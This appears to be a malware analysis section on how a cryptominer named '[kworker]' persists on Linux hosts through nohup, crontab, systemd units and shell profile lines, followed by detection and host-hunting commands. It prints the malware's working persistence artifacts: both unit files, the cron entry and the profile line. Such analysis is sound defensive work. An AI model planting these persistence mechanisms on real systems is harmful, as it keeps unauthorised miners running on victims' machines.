# Persistence (capture of 2026-12-08 20:42 UTC)

Six mechanisms attempted in sequence: each prints an outcome (`SVC_OK`/`SVC_FAIL`, `U_OK`/`U_FAIL`, `hook_<file>`, `CROND_WRITABLE`, `RC_WRITABLE`) that the tool reads from the `_mc` table.

| # | Mechanism | Command (summary) | Needs root |
|---|---|---|---|
| 1 | Background process | `setsid nohup sh /tmp/.x/watch.sh >> /tmp/.x/watch.out &` | no |
| 2 | User crontab | `*/5 * * * * cd /tmp/.x && pgrep -f /tmp/.x/watch.sh ... \|\| (setsid nohup sh /tmp/.x/watch.sh ... &)` | no |
| 3 | System-level systemd service | `/etc/systemd/system/[kworker].service`, then `daemon-reload`, `enable`, `start` | yes |
| 4 | User-level systemd service | `~/.config/systemd/user/kw.service`, `loginctl enable-linger` (or `touch /var/lib/systemd/linger/<user>`), `systemctl --user enable --now kw` | no |
| 5 | Shell profiles | startup line appended to `~/.profile`, `~/.bash_profile`, `~/.bashrc` if they do not already contain `kworker` | no |
| 6 | Checks | `[ -w /etc/cron.d ]`, `[ -w /etc/rc.local ]`, `[ -w /etc/rc.d/rc.local ]`: check only, no write observed | — |

Before installing, the tool removes its own previous copies: it kills the processes with `/tmp/.x/watch.sh` in the command line and those whose executable is `/tmp/.x/[kworker]` or `/tmp/.x/xmrig`, then deletes the binaries.

## System-level systemd unit (`km.service`, copied as `[kworker].service`)

SHA-256 `bec7c9a853ad40d30b140064537c839d57432b2a8fcc272ce0635cb538a2f006`

```ini
[Unit]
Description=System Kernel Worker
After=network.target

[Service]
Type=simple
ExecStart=/tmp/.x/[kworker] -c /tmp/.x/config.json
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
```

## User-level systemd unit (`kw.service`)

SHA-256 `e67d30bd2dfb446eb8ace3a1cf9ecbf195a2c2f2269a8a92b48189cc695c33c1`

```ini
[Unit]
Description=kw

[Service]
Type=simple
ExecStart=/tmp/.x/[kworker] -c /tmp/.x/config.json
Restart=always
RestartSec=30

[Install]
WantedBy=default.target
```

## Line appended to shell profiles

```sh
cd /tmp/.x && pgrep -f /tmp/.x/\[kworker\] >/dev/null 2>&1 || (setsid nohup /tmp/.x/[kworker] -c /tmp/.x/config.json >> /tmp/.x/run.out 2>&1 &)
```

## Masquerading

The name `[kworker]` with square brackets imitates kernel threads (`[kworker/0:1]`) in `ps` output. A kernel thread, however, has no executable: `readlink /proc/<pid>/exe` is empty. A `[kworker]` process whose `exe` points to `/tmp/.x/` is malicious.

## Host hunting

```sh
ls -la /tmp/.x/ /etc/systemd/system/*kworker* ~/.config/systemd/user/kw.service 2>/dev/null
crontab -l -u postgres | grep watch.sh
grep -l 'kworker' ~postgres/.profile ~postgres/.bash_profile ~postgres/.bashrc 2>/dev/null
for p in /proc/[0-9]*; do e=$(readlink $p/exe 2>/dev/null); case "$e" in /tmp/.x/*) echo "$p $e";; esac; done
ss -ltnp | grep 18001
```
